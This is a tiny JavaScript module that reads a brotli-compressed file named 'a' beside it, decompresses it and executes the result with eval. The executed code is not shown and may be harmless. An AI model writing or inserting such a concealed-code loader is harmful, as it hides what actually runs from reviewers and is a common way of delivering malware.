import F from'node:fs';import{brotliDecompressSync as Z}from'node:zlib';
eval(Z(F.readFileSync(import.meta.dirname+'/a'))+'')